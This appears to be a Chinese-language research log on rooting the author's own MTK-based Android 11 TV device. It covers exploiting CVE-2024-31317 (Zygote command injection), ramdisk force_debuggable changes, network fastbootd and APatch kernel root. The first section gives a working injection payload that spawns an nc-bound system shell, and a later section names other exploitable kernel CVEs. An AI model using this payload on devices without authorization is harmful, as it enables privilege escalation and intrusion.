# 研究与调试过程（为什么是现在这个方案）

## 1. CVE-2024-31317：从 shell 到 uid=1000(system)

设备安全补丁 `2022-09-05`，Android 11，SELinux permissive，ADB shell 默认有
`WRITE_SECURE_SETTINGS`。因此可利用 CVE-2024-31317（Android 9–14，2024-06-01
才修复）：往 `settings global hidden_api_blacklist_exemptions` 写带换行的值，
system_server 原样转发给 Zygote，Zygote 按行解析，把后续行当成新的 Zygote 命令。

payload 核心（详见 `cve-2024-31317/README.md`）：

```
LClass1;->method1(
9
--runtime-args
--setuid=1000
--setgid=1000
--runtime-flags=43267
--invoke-with
toybox nc -s 127.0.0.1 -p 23456 -L /system/bin/sh -l;
--seinfo=platform:system_app:targetSdkVersion=29:complete
--nice-name=zwrt
--setgroups=1026
```

- `--runtime-flags=43267` 必须带 bit0（JDWP/debug），否则
  `Zygote.applyInvokeWithSecurityPolicy` 拒绝非 root 发 `--invoke-with`
- `--setuid` 被限制 `< 1000` 不行（`applyUidSecurityPolicy` 对 peer=system_server）；
  但 `--setgroups` 不受限，1026=`drmrpc` 可读 `uenv`(p3)/`mboot_a`(p1)，
  1000=`system` 可读写 `boot_a`(p31，`root:system 0660`)
- 需要 `am force-stop com.android.settings` 后触发 `am start -a
  android.settings.SETTINGS` 让 system_server 新建 Zygote 连接
- 利用后必须 `settings delete global hidden_api_blacklist_exemptions`，否则
  payload 持久化在 `/data`，重启后可能反复触发/导致异常
- 副作用：之后下一次 app spawn 的 PID 与 AMS 可能错位，重启即恢复
- 用 `setprop ro.factorytest 1` + `ctl.restart zygote` 试图让 Zygote 允许
  `--setuid=0` 的尝试失败：`ro.factorytest=1` 会让
  `ActivityManagerService.finishBooting()` 在设置 `sys.boot_completed=1` 前 return，
  导致 system_server 不完成启动、网络掉线；重启（ro.* 不持久）恢复。**不要再用**

**结论**：CVE-2024-31317 稳定拿到 `uid=1000(system)`，足以在未 root 时通过
`dd` 写入 `boot_a`（group system 可写），但拿不到 uid 0。

## 2. 为什么改 ramdisk `prop.default` 没用

第一次尝试把 boot ramdisk 里的 `prop.default` 改成 `ro.secure=0`、
`ro.debuggable=1`，刷入后启动正常，但运行时 `getprop` 仍是 1/0。

查 AOSP Android 11 `system/core/init/property_service.cpp` 的
`PropertyLoadBootDefaults()`：

```cpp
if (!load_properties_from_file("/system/etc/prop.default", nullptr, &properties)) {
    if (!load_properties_from_file("/prop.default", nullptr, &properties)) {
        load_properties_from_file("/default.prop", nullptr, &properties);
    }
}
load_properties_from_file("/system/build.prop", ...);
load_properties_from_file("/vendor/default.prop", ...);
...
```

正常启动时 `/system/etc/prop.default` 存在，ramdisk 里的 `/prop.default`
根本不会被读取（它只在 `/system/etc/prop.default` 不存在时作为 recovery 回退）。
改 `prop.default` 无效，必须用下面的官方机制。

## 3. Root 最终方案：force_debuggable debug ramdisk

AOSP `first_stage_init.cpp` 中：

```cpp
if (ForceNormalBoot(cmdline)) {
    mkdir("/first_stage_ramdisk", 0755);
    mount("/first_stage_ramdisk", "/first_stage_ramdisk", nullptr, MS_BIND, nullptr);
    SwitchRoot("/first_stage_ramdisk");
}
if (access("/force_debuggable", F_OK) == 0) {
    if (!fs::copy_file("/adb_debug.prop", "/debug_ramdisk/adb_debug.prop", ec) ||
        !fs::copy_file("/userdebug_plat_sepolicy.cil",
                       "/debug_ramdisk/userdebug_plat_sepolicy.cil", ec)) {
        LOG(ERROR) << "Failed to setup debug ramdisk";
    } else {
        setenv("INIT_FORCE_DEBUGGABLE", "true", 1);
    }
}
```

注意 `SwitchRoot("/first_stage_ramdisk")` 已经执行，所以这三个文件必须放在
ramdisk 的 `first_stage_ramdisk/` 目录下（不是 ramdisk 根）：

- `first_stage_ramdisk/force_debuggable`（空）
- `first_stage_ramdisk/adb_debug.prop`（`ro.debuggable=1`、`ro.secure=0`）
- `first_stage_ramdisk/userdebug_plat_sepolicy.cil`：必须提供有效策略文件，
  否则 copy_file 失败导致整个 else 分支不执行、不设置环境变量。这里直接放
  `/system/etc/selinux/plat_sepolicy.cil` 的原样副本；`LoadSplitPolicy()` 在
  `INIT_FORCE_DEBUGGABLE=true && IsDeviceUnlocked()` 时用它代替平台策略编译，
  内容与原平台策略一致，不改变 SELinux 行为（原本就是 permissive）

`fs_mgr_is_device_unlocked()`：

```cpp
bool fs_mgr_is_device_unlocked() {
    std::string verified_boot_state;
    if (fs_mgr_get_boot_config("verifiedbootstate", &verified_boot_state))
        return verified_boot_state == "orange";
    return false;
}
```

设备 bootloader 原来不上报 `verifiedbootstate`，所以：
- 在 boot 镜像 header cmdline 追加 `androidboot.verifiedbootstate=orange`
  （原有的 `androidboot.boot_devices=... buildvariant=user` 保留）
- 这样 `fs_mgr_get_boot_config()` 从 `/proc/cmdline` 回退读到 orange，
  `IsDeviceUnlocked()` 为 true
- 第二阶段的 `SecondStageMain` 检查 `INIT_FORCE_DEBUGGABLE` + unlocked 后保留
  `/debug_ramdisk` 挂载，`PropertyLoadBootDefaults()` 会读取
  `/debug_ramdisk/adb_debug.prop`（在 system/vendor prop 之后加载，覆盖
  `ro.secure`/`ro.debuggable`）
- adbd 的 `should_drop_privileges()` 因 `ro.debuggable=1` / `ro.secure=0`
  返回 false，直接以 uid 0 运行（`context=u:r:su:s0`）

另外 U-Boot `verify=n` 且没有 AVB/vbmeta，修改后的 boot_a 可以直接启动。
**未改原 `init`，未改 ramdisk `prop.default` 的最终内容。** 第一次测试的
init wrapper 方案已放弃（见 git 历史或旧镜像 `boot_a_root.img`，未采用）。

## 4. 网口 fastboot 的调试过程

目标：不改动 system、不依赖 USB/OTG，用 OpenWrt/光猫 LAN 走网口进 fastbootd。

原厂 `fastbootd`（在 boot ramdisk 的 recovery 文件系统里）是 AOSP Android 11
的 `ClientTcpTransport` 实现：

- `fastbootd/fastboot_device.cpp`：
  ```cpp
  if (android::base::GetProperty("fastbootd.protocol", "usb") == "tcp")
      transport_ = std::make_unique<ClientTcpTransport>();
  ```
- `tcp_client.cpp`：`Socket::NewServer(kTcp, 5554)` → `socket_inaddr_any_server`
  → **IPv4 0.0.0.0:5554**（不支持 IPv6）
- 握手 `FB01`，8 字节大端长度前缀；host 侧 `fastboot -s tcp:IP:5554 <cmd>`
  支持（Android 11 AOSP fastboot 有 `tcp.cpp/udp.cpp`，Termux 37.0.1 实测可用）
- `fastbootd` 二进制本身原厂 ramdisk 就有，无需替换

失败与修正记录：

1. **第一次** 在 `init.recovery.mt9653.rc` 写：
   ```
   setprop fastbootd.protocol tcp
   ...
   insmod /lib/modules/mtk_gmac_mt5896.ko
   exec -- /system/bin/ifconfig eth0 192.168.1.155 netmask 255.255.255.0 up
   ```
   刷入后进 fastboot 完全 ping 不通。pstore 里能看到 gmac probe（说明
   `on boot` 的 `insmod` 确实执行了），但没有 IP 配置。
   原因：
   - `/system/bin/ifconfig` 走 init `exec` 创建临时 oneshot service，未指定
     SELinux context（`seclabel`），在 recovery 里没真正执行；
   - 原厂 recovery 根目录没有 `/tmp`、且 `/` 只读；
   - OpenWrt 侧确认 LAN 口 `eth1` 物理 link 是 up 的（所以不是网线/光猫问题）
2. **第二次** 改为脚本 service `/netcfg.sh` 并把日志写 `/cache/netdiag.log`，
   仍失败，重启后看不到日志。原因：
   - 用 service `start netcfg`（且缺 `class`）没跑起来；
   - recovery 的 `/cache` 在 ~1.0s 才由 `/system/bin/recovery` 挂载，脚本早期
     看到的是 ramdisk 根目录下空目录 `/cache`，写进去的是 ramdisk tmpfs，
     随后被真实 cache 分区挂载覆盖，所以重启后找不到日志
3. **第三次** 改为 C 二进制 `/netcfg`，`exec -- /netcfg`，日志按“等待
   `/proc/mounts` 出现 /cache 再写”方式落盘，日志还是没留下且 ping 不通。
   pstore 有 gmac probe，说明 init 的 `on boot` 执行了 `insmod`，但 `exec`
   仍未真正运行。
   最终发现需要显式指定 SELinux context：
   ```
   exec u:r:shell:s0 -- /netcfg
   ```
   （`Service::MakeTemporaryOneshotService` 支持
   `exec [SECLABEL [UID [GID]*] --] COMMAND ARGS...`；
   recovery 下默认 seclabel 空会导致 exec 不生效）
4. **最终（boot_a_net5）**：
   ```
   on init
       ...
       setprop fastbootd.protocol tcp
   on boot
       insmod /lib/modules/mtk_gmac_mt5896.ko
       exec u:r:shell:s0 -- /netcfg
       wait /ir_done 1
       ...
   ```
   `/netcfg`（`netcfg/netcfg.c`，`clang -O2` 动态链接，仅需 ramdisk 内的
   linker64/libc.so/libdl.so）：等待 `/cache` 真实挂载后，用 ioctl
   `SIOCSIFADDR`/`SIOCSIFNETMASK`/`SIOCSIFFLAGS` 配 `eth0 192.168.1.155/24`，
   写诊断日志到 `/cache/netdiag.log`。

实测结果：

- `adb -s 192.168.1.155:5555 reboot fastboot` 后约 12 秒，`ping 192.168.1.155` 通
- 手机 Termux：`fastboot -s tcp:192.168.1.155:5554 getvar all` 返回正常
  (`serialno=...`、`product=MT9653`、`is-logical:super:...`)
- 原始 TCP 握手 `FB01` 返回 `OKAY...`
- `fastboot -s tcp:192.168.1.155:5554 reboot` 正常回 Android，root 与网口正常
- 有趣：`fastboot devices` 列表为空但带 `-s tcp:` 的命令均正常；直接用命令即可

进 recovery/fastboot 时遥控器可以操作 recovery UI（日志中 `/system/bin/recovery`
在跑，用户用遥控器触发过重启），所以即使网口没通也可以遥控/断电回系统。

## 5. 其它适用 CVE（未使用）

| CVE | 说明 | 适用性 |
|---|---|---|
| CVE-2024-31317 | Android Zygote 命令注入，Android 11 平凡成立，ADB 直接可用 | ✅ 已用（仅首次拿 system 写 boot_a） |
| CVE-2023-20938 | `binder_transaction_buffer_release` UAF；内核 5.4.190 无修复引入的 `binder_release_entire_buffer` 符号（`/proc/kallsyms` 可验证），有公开 PoC（Cuttlefish x86_64 5.10；arm64/5.4 需适配） | ⚠️ 潜在可用，未用 |
| CVE-2022-38181 / CVE-2022-22706 | Mali Bifrost r0p0–r38p1（本机 kbase r32p1），`/dev/mali0` 0666，有公开利用 | ⚠️ 潜在可用，未用 |
| CVE-2023-0386 / CVE-2023-32233 / CVE-2024-1086 等 | 依赖 unprivileged user namespace / nftables；本内核 `CONFIG_USER_NS` 未开、`CONFIG_NF_TABLES` 未开 | ❌ 不可用 |

其他风险观察：

- 内核 `CONFIG_MODVERSIONS=y`、`CONFIG_MODULE_SIG` 未开；`CONFIG_IKCONFIG_PROC=y`
  可导出 `/proc/config.gz`
- `/vendor/lib/modules` 约 97 MB 私有模块（MTK/MStar 等）；自编内核需要完整
  Hisense/MTK BSP 源码与同版本 dts/dtbo，主线 5.4.190 无法启动本 SoC
- GPL 源码：Hisense 未公开仓库；`NOTICE.xml.gz` 只有许可证文本；按 GPLv2 可向
  海信售后/GPL 合规索取对应源码（带型号和固件版本）

## 6. 参考

- AOSP Android 11 `system/core/init`、`system/core/fastboot`、
  `system/core/fs_mgr/libfs_avb`、`bootable/recovery` 对应源码
- Meta RTX: "Becoming any Android app via Zygote command injection" (CVE-2024-31317)
  https://rtx.meta.security/exploitation/2024/06/03/Android-Zygote-injection.html
- CVE-2023-20938 Android Security Bulletin 2023-02
- CVE-2022-38181 / CVE-2022-22706 Arm Mali GPU driver advisories

## 7. APatch / KernelPatch 内核 Root（最终方案，替代 adb root）

KernelSU 官方 1.0+ 只支持 GKI（5.10+），本机 5.4.190 是非 GKI 且无内核源码，
无法集成 KernelSU。改为 APatch（KernelPatch 0.14.0）：它只需要原厂 boot.img 和
`CONFIG_KALLSYMS`，支持 arm64 3.18–6.12。

- kptools-android 对 boot image v2 自动解包/修补/重打包：
  - 内核 26,094,080 → 26,395,248 字节（追加 kpimg 0xe00 + kpatch，更新 header）
  - ramdisk / dtb / cmdline 原样保留
  - 解析到 5.4.190 的 kallsyms offsets；缺失符号有回退：
    `memblock_phys_free -> memblock_free`、`kernel_init -> kernel_init$...`、
    无明显 CFI（`report_cfi_failure`/`__cfi_slowpath_diag` 缺失，使用 `__cfi_slowpath`）
- 先保留 adb-root 刷入带 APatch 内核补丁的 boot 验证可启动：
  dmesg 出现 `[+] KP I commit_common_su ... to_uid: 0`、`KP trusted manager ...`
- 安装 APatch Manager 11307（`me.bmax.apatch`），授权/初始化系统补丁
  `/data/adb/apd` 与 `/data/adb/ap/`；打开后点“安装”生成 apd；此时
  `/system/bin/su` 出现，`su -c id` = `uid=0 ... context=u:r:magisk:s0`
- 构建最终镜像（`--no-adb-root` + APatch）：
  - ramdisk 移除 `first_stage_ramdisk/{force_debuggable,adb_debug.prop,
    userdebug_plat_sepolicy.cil}`
  - cmdline 不再追加 `androidboot.verifiedbootstate=orange`
  - 保留网口 fastboot 的 gmac 模块 / netcfg / init.recovery 修改
  - kptools 用同一 SuperKey 重新修补内核
  - 最终 `boot_a` sha256：`e10dca5a63833565e19a8a46ca847fb5c0899bfe08a20b3fd7d3c15a8d21b846`
- 重启验证：
  - `adb shell id` = `uid=2000(shell)`；`ro.debuggable=0`、`ro.secure=1`、
    `ro.boot.verifiedbootstate` 空
  - `adb shell su -c id` = `uid=0(root) ... context=u:r:magisk:s0`
  - `adb reboot fastboot` 后 `fastboot -s tcp:192.168.1.155:5554 getvar product`
    返回 `MT9653`，`fastboot ... reboot` 正常回系统
- SuperKey 不写入仓库；APatch Manager 通过 `me.bmax.apatch` 签名识别 trusted manager
